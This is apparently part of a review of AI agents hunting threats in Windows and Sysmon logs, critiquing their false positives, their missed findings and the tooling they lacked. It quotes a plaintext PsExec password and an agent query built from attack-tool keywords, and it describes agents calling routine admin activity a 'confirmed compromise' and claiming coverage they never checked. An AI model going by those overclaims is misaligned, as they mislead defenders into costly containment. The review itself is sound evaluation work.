`4648` explicit-credential logons and `4697` service installs. It finds the two `PSEXESVC` service
installs on hq02/hq12, both by `localadministrator`, and immediately says the right thing:
"let me establish the baseline of whether psexec is normal here".

**Turn 14–16 — built the baseline properly, and got the right answer.** `4697` PSEXESVC before the
window: 6 rows on `localadministrator`. Across four days: **2 per day, 2 hosts per day**. Its own
conclusion at turn 18: "PSEXESVC is a steady ~2/day baseline (routine admin)". That is correct, and
it is the single most important fact in the run.

**Turn 20 — solved the JSON trap.** `AND raw LIKE '{%'` before `json_extract_string` gets the
Sysmon process census that killed three other runs (turns 18/20 in section 2, 13/15/18 in section
3). This is the guard the tool guide should have given; this run found it in one query.

**Turn 25–29 — read the actual command line and understood it.** `psexec -i \\hq02… -u
office\tovand -p summer1994 cmd /accepteula`, launched from hq20 as `localadministrator` with
parent `cmd.exe` under `explorer.exe`. It names the real finding correctly (credentials in plaintext
in a logged command line, 7 of them) and then asks "is hq20 a normal launch point". Good hunter
behaviour: the event's meaning first, then the origin.

**Turn 37–43 — chased the beachhead and did not find one.** No type-10/2 logon and no 4625 on
hq20 for `localadministrator` — though both queries filter `SubjectUserName`, which is the wrong
side of a 4624 (see 5.2d), so the honest reading is "not established", not "absent". It also reads full CrateBot rows
(turn 43) and sees `VBoxService.exe → vbox_stat --machinereadable -- C:\Temp\CrateBot\command.json`
on all 20 workstations, ~100/host/day, from Oct 29 — and writes "which suggests baseline rather
than a 4-day burst".

**Turn 45 — then ranked both as hostile anyway.** CASE 1 "HIGH — active, ongoing lateral
movement"; CASE 2 "HIGH — the standing implant"; bottom line "A confirmed, ongoing compromise".

### 5.2 Wrong meaning

**(a) "A legitimate admin does not run remote-exec from a single workstation into 7 different
machines over 3 days."** — report, CASE 1. Its own baseline (turn 16: 2/day, 2 hosts/day, same
account, same source, all four days) says this is exactly what happens here every day. Every
feature it lists as hostile is what a sysadmin at a desk looks like: one launch host (`hq20` is the
admin's workstation — the `localadministrator` profile is there and `explorer.exe` is the parent),
one shared admin account, one credential per target (PsExec **requires** `-u`/`-p` per target), a
GUI session, and `taskkill` to close the session. The report is arguing against the answer it
established at query 18.

**(b) "A 'CrateBot' agent beaconing from every workstation … the attacker's beacon/tasking
channel … the standing implant that CASE 1 is spreading."** — report, CASE 2, ranked HIGH. The rows
it read at turn 43 are `VBoxService.exe` and `vbox_stat --machinereadable -- C:\Temp\CrateBot\command.json`
on all 20 hosts, from the first day of data, driven by each user's session. `VBoxService` is VirtualBox
Guest Additions; `vbox_stat` reads guest properties from a file. This estate is virtualised (`VBoxService` is also the
top process image on the estate in the other process censuses, sections 2 and 5). The reading it calls "the
innocent reading … a benign 'Crate' CI/VDI tool" is the correct one, and it had the evidence —
including its own sentence "which suggests baseline". It then wrote "Treat as malicious until
proven otherwise."

**(c) "I also could not map the outbound C2 connection (Sysmon event-3 destination IPs did not
populate in my queries)."** — report, CASE 1. It queried `$.data.RecipientIp` (turn 22) — a field
that does not exist, so 16,591 rows of `None` — then read one raw event-3 row at turn 25 which shows
`SourceIp` and `DestinationIp` plainly, and never re-ran the aggregation. The gap is a wrong field
name it had already corrected in front of itself.

**(d) "No RDP (type-10) 4624 for localadministrator on hq20"** as evidence the beachhead is
missing. It may be right that there is no such row, but it looked at `SubjectUserName`; for 4624 the
account that logged on is `TargetUserName`. At turn 37 it selected `SubjectUserName =
'localadministrator'` and got 0 rows from a table where the earlier 4697s show `localadministrator`
as the **subject** and the 4648s show it as target. Whether hq20 has a type-10 logon for that
account is still open; the query as written cannot find it. (The honest statement is "I could not
establish it", not "there is none".)

**(e) "Top Sysmon process images … no PowerShell anywhere"** — true and well-checked for the
normal day; it is the correct discriminator against the attack day, where `Windows PowerShell`
exists only during the intrusion (section 4.2b). Credit where it is due: this run would have
noticed a PowerShell-dense day.

### 5.3 What it never asked

1. **"What is `hq20`?"** It is the only PsExec launch host for four days and the profile is
   `localadministrator`. One question — is this the admin workstation or a compromised one — and
   the answer is in the launcher's own account and session type. It never asks.
2. **"Does the same `localadministrator` also log on to the targets — and with which logon type?"**
   It saw the 4697 service installs *as* that account on hq02/hq12 but never looked for the matching
   4624 there (the same query it ran on hq20).
3. **"What is `VBoxService`?"** The whole CrateBot case turns on it. It never asks what the parent
   process is, though it is the single most common image on the estate (2,398 executions/day, turn
   20's census).
4. **"Are these credentials used anywhere else?"** Seven plaintext passwords for named accounts is
   a lead of its own; it stops at "rotate them".

### 5.4 The report

**Would I act?** No — and this is the most expensive false positive of the five. The bottom line
("confirmed, ongoing compromise … contain first") would have an analyst isolate hq20, hq02, hq12,
hq01, hq06, hq07, hq10, hq11, hq19 and revoke eight accounts, on a quiet Friday. The one genuinely
useful finding — seven domain passwords in plaintext in a Sysmon command line — is buried inside a
false case instead of standing on its own, where it would be acted on immediately and cheaply.

**Certainty.** It writes "confirmed" and "If hostile (it is)" about a pattern it had already
measured as 2-per-day baseline. This is the failure the operator named: daily admin work read as a
confirmed compromise. The mechanism is visible: the run's baseline query and its conclusion are
three hundred lines apart, and the conclusion did not consult the baseline.

**Tool cost.** Low, comparatively: ~6 of 45 queries lost (one JSON error at 18, a `SELECT … FROM
(SELECT 1) x` at 27, an `ORDER BY t` not in the GROUP BY at 33, an empty `4625` probe at 31, and
the `RecipientIp` field at 22 and again at 25). It is also the slowest run (22 minutes) because it
read long raw rows instead of projecting fields — the opposite trade from the SQL-error runs.

---

## 6. Conclusions

| run | found | missed | said that was not true |
|---|---|---|---|
| inkling / attack | 08:50 download→exec, 09:33 discovery, 10:07–10:08 C2 + SMB fan-out, SSH brute force | origin host (pv1c2), SYSTEM implant (notepad), nmap, 2×/24 ping sweep, `net.exe`, `l_test.exe` | registry "persistence"; DC machine-account logons as evidence; "nothing after 10:08" |
| inkling / normal | an admin PsExec pair; the only POST of the day | the address book in its own rows | "raw truncated" (it was not); the POST as a lead |
| raon / attack | SSH brute force; BIRD noise | everything else, including the four rows it read at 08:50 | "benign scripted job"; "flows entirely internal"; "no host can be identified" |
| flint / attack | the download, with a sound history baseline; the staged zip | nmap's identity; everything after 11:26; the origin host | "psexe-related"; "PowerShell series match background"; "no later step" |
| qwen / normal | plaintext credentials in a logged command line; a correct psexec baseline | — (no intrusion to find) | "confirmed, ongoing compromise"; CrateBot as a standing implant; "event-3 IPs did not populate" |

Four abilities explain almost all of it. They are ordered by how much of the above they account
for, and each is classified by what is actually missing — model knowledge, use of knowledge it has,
the record/tool, or something no small model will do alone.

### 1. Follow the host, not the address

**What is missing.** Every failed run used an IP address as its join key and never used the `host`
column as one. Inkling got the four-row process table that is the whole first stage and then only
ever queried event 1 inside a time slice around a string it had already found; raon counted 349
Sysmon rows on `media` and read none; flint read two event-11 rows and never the event-1 rows for
the staging it was looking at. The result is that all three stopped where the string they were
chasing stopped — 10:08 for inkling, 11:26 for flint — while four more hours of the operator's work
sat in the process table of the host they had already identified. It also cost the origin every time: no run
asked what `192.168.2.11` was, though the answer (`pv1c2.radio`) was in the row each of them
printed. qwen is the exception that proves it: it enumerated process images (turn 20) and built a
parent/child chain (turn 37), on the one day with nothing to find.

**Classification.** Mostly *something it knows and does not use*, and secondarily *the record
prevents it*. The models understand process trees (inkling reconstructs one at turn 20; qwen builds
one at turn 37). What the record does not give them is a process table: parent and child are two
`raw` strings to be matched by hand, and the fields that carry the link (`ParentImage`,
`CommandLine`, `CommandLine`'s tail) are exactly the ones the 500-character cell cut removes. On
the attack day the single most valuable query — `select t,image,parentimage,user,commandline from
processes where host='media…' order by t` — is expressible in nothing less than a JSON extraction
per field plus a hand-join on `ProcessGuid`.

**What in the surroundings would produce it on a case none of us has thought of.** A **normalised
process view** as part of the evidence surface: `processes(t, host, pid, ppid, image, parent_image,
user, integrity, commandline)` projected by the source itself, with the full command line (no cell
cut). Then "what has this host been running" is one query on any case, in any estate, without
anyone having thought to ask it. The shared seam already runs every query against a store; the
store can expose one more read-only relation per language and the model will find the process tree
the way it found `source` — because it is in `select * from` reach. A second, cheap addition with
the same effect: an **address book** derived from the same rows (`ip → hostname → role`), so the
origin question is `join` rather than `LIKE`.

### 2. Baseline the behaviour, not the volume

**What is missing.** The runs that made a false claim made it by judging a behaviour inside the
window against nothing. The POST (section 2): 1 in the window, 157 two days earlier. The DC
machine-account logons (section 1): 144 on the attack day, 220–234 on every prior day — the
quietest day of the week, presented as attack evidence. The psexec pattern (section 5): measured at
2/day for four days by the run itself, then called "active, ongoing lateral movement". CrateBot:
~100 calls/host/day from the first hour of data, called a "standing implant". Conversely the one
run that compared a *specific indicator* to its history (flint: `25.18.17.86` = 0 before the
window) produced the only justifiably confident case of the five.

**Classification.** *Something the models know and do not use* — qwen says "let me establish the
baseline" without being told, and then does not consult it — reinforced by *the tool*. Baselining
every lead is expensive: the history is 2.26M of the 2.94M rows, so each `count(*) filter (where t <
window)` is a full scan (flint's took 3.6–4.5 s), and the model has to construct "before the
window" itself on every query. It spends the query budget on novelty and has none left for
comparison.

**What in the surroundings would produce it.** Make comparison structural: run every query **twice**
— over the window, and over an equal-length period immediately before it — and return both. The
seam's `query(text, window)` already takes a window; the code layer can call it a second time with
`Window(start - len, start)` and label the rows. Then "is this rare" is answered by the tool on
every case, including ones nobody anticipated, and the model's job is to read two columns rather
than to remember to go looking. This is also where the *claim checker* should act: a sentence of
the form "X is anomalous / new / ongoing" is only admissible with a baseline count attached, and the
code can demand the count because it already ran it.

### 3. Read what wrote the line, not just what the line says

**What is missing.** The meaning errors are not failures of general knowledge; they are failures to
recognise the logging stack's own artefacts. `RuleName: InvDB-Path` under `\REGISTRY\A\{GUID}` is
Sysmon's file inventory — read as attacker persistence (section 1). `psexec\nmap_service.vcproj`
inside `nmap-7.70\nselib\data\` is a file in a scanner's source tree — read as the operator's tool
(section 4). `-p summer1994` in an admin's PsExec is a credential-hygiene finding — read as lateral
movement (section 5). `vbox_stat --machinereadable -- …command.json` is VirtualBox Guest Additions —
read as a beacon (section 5). `WmiPrvSE → cmd.exe /Q /c → \\127.0.0.1\ADMIN$` is remote execution —
read as a local script (sections 1 and 4).

**Classification.** A mix, and the mix matters. The Sysmon-`InvDB` and VirtualBox cases are
*knowledge about the producer* that no prompt will supply for every agent, and that a small model
will not invent — *no small model will do this alone*. The `\nmap` case is a *record/encoding*
failure: a backslash-separated path where `\n` is read as an escape, so the tool name disappears;
code must decode and re-render paths. The `ADMIN$` redirect is *knowledge the model has* (it is the
best-known remote-exec artefact in Windows logging) that it does not apply because it never looked
at the row's redirect field.

**What in the surroundings would produce it.** **Provenance on every source and every row**: which
agent produced this line, which fields are that agent's own bookkeeping, and a corroboration check
in code ("does a second, independent source say the same thing?"). Sysmon's `InvDB` rows are
self-identified — `RuleName` is printed in the row and the same event (Sysmon 13) appears 2,261
times across the week, on every host. (Observed: the rows come from `svchost.exe`, carry a product
`RuleName`, and point at `\REGISTRY\A\{GUID}`. Inferred: that is Sysmon's file-inventory archive,
not a run key.) A surface that says *this row is the agent describing itself* kills the
persistence claim without a rule. And a **canonical rendering of paths and command lines** (decoded, escaped,
with a tail-fetch when the value is longer than the display) removes the `nmap`→`map` class
entirely. Neither is a rule about attacks; both are facts about the estate's own plumbing, which is
what a novel case is made of.

### 4. Know what you did not look at, and say only that

**What is missing.** Four reports make completeness claims their queries do not support: "nothing
after the C2 connection at 10:07-10:08"; "no later 'after' step"; "Sysmon network flows entirely
internal"; "I examined and dismissed … apache access/error, syslog, bird.log" (no apache row was
read). These are the sentences an analyst uses to stop. They are also the cheapest to get right,
and the run has no record of its own coverage to check them against.

**Classification.** *Something it knows and does not use* plus *the tool*: the harness stores what
was asked and returned (it writes every exchange to `.jsonl`), but nothing hands that back to the
model as coverage, and nothing marks a source as unread. The 500-character cut also manufactures
false gaps ("the raw was truncated in display"), which the model then reports as record
limitations.

**What in the surroundings would produce it.** A **coverage ledger** kept by the code: which
source × host × hour buckets were actually returned, which were only counted, which were never
touched — and a report step that turns any "nothing" / "dismissed" sentence into a lookup against
it. The model does not need to be told to be honest; it needs the honest state to be visible when it
writes. On a case nobody anticipated, that is the difference between "I found nothing" and "I did
not look here", and only the second is safe.

### The seam, in one paragraph

`EvidenceSource` is the right boundary, and `query(text, window)` is already enough to carry
abilities 2 and 4 without changing a line of the contract: the code can run a query twice and can
count what it returned. Ability 1 needs one more relation in the source's own language (a process
view, or at minimum the fields uncut). Ability 3 needs provenance metadata on the source – a
`guide` sentence is not enough, but a `guide` that says "Sysmon writes its own inventory rows with
`RuleName` set; `\REGISTRY\A\{…}` is the agent, not the attacker" would have saved the single
most confident wrong claim in section 1, and it is a fact about the source, not a rule about
attacks.

---

## 7. What I would challenge in the direction

**a) The prohibition on naming tools is aimed at the wrong failure.** The direction says anything
that names an attack, tool, technique, host or sourcetype in decision code or prompts is a defect.
None of the failures above came from vocabulary. The run with no tool vocabulary and no playbook
(inkling) invented a persistence mechanism and missed four hours of activity; the run with the most
tool-shaped query (`psexec`, `mimikatz`, `cobalt`, `certutil`, `bitsadmin` — qwen, turn 22) found
nothing it wasn't shown, and its two cases were both false. What the evidence supports is a
prohibition on *unbacked conclusions* and a requirement for *coverage and comparison*, not on
words. Keeping the vocabulary rule is fine; expecting it to fix meaning is not, and enforcing it
harder will cost the model the one lever it used well (knowing what `ADMIN$` and `-p` mean).

**b) A vote of weak hunters does not recover a case none of them saw.** The planned council of
three would, on this day, have voted: inkling "media compromised via download at 08:50"; raon "SSH
brute force from 192.168.4.12"; flint "media PowerShell download at 08:50, psexe later". All three
would have agreed on `media` and the SSH attempts, and none would have produced `pv1c2`, the
implant, or the sweep. Agreement here measures a shared blind spot, not truth. Council or ledger,
neither adds information the individual runs did not collect; the information was in the record and
unread. Build ability 1 first, then vote.

**c) Claim-grounding will pass the wrong reports.** The measured result — 473 of 498 facts were in
the returned rows — is real and is exactly why a checker that verifies "this address / file / count
appears in a returned row" would pass "benign scripted job", "InvDB persistence" and "CrateBot
implant": every token was in a row. The rows were quoted correctly and understood wrongly. A
checker worth building checks the *inference*: it asks for the query that covers a negative claim,
for the baseline behind an "anomalous", and for the second source behind an attribution.

**d) The query budget is not the binding constraint; the dialect is.** 9 of 38 queries lost in
raon, ~12 of 45 in flint, 9 of 45 in inkling-normal — 20–27% — to `json_extract_string` over a
mixed table, escaped quotes in a literal, reserved-word aliases, aggregate-in-`GROUP BY`, a
case-sensitive `LIKE`, a wrong column name. Raising 45 to 60 buys less than fixing the guide and
the table: one `json` column (or a `try_json` guard in the source's `query`) and a `sed`-proof
example would have returned ~15 queries to each run. The models were not short of ideas; they were
short of working SQL.

**e) In fairness to the direction: the failures are not a small-model ceiling.** Nothing above
needs a larger model. Each missed ability is a join, a second run of the same query, a piece of
provenance, or a ledger — all of which code can supply to a 17 GB model on this hardware. That is
the strongest evidence in this review for "the model investigates, code keeps it honest", provided
the honesty is about *coverage and comparison* and not only about claims.
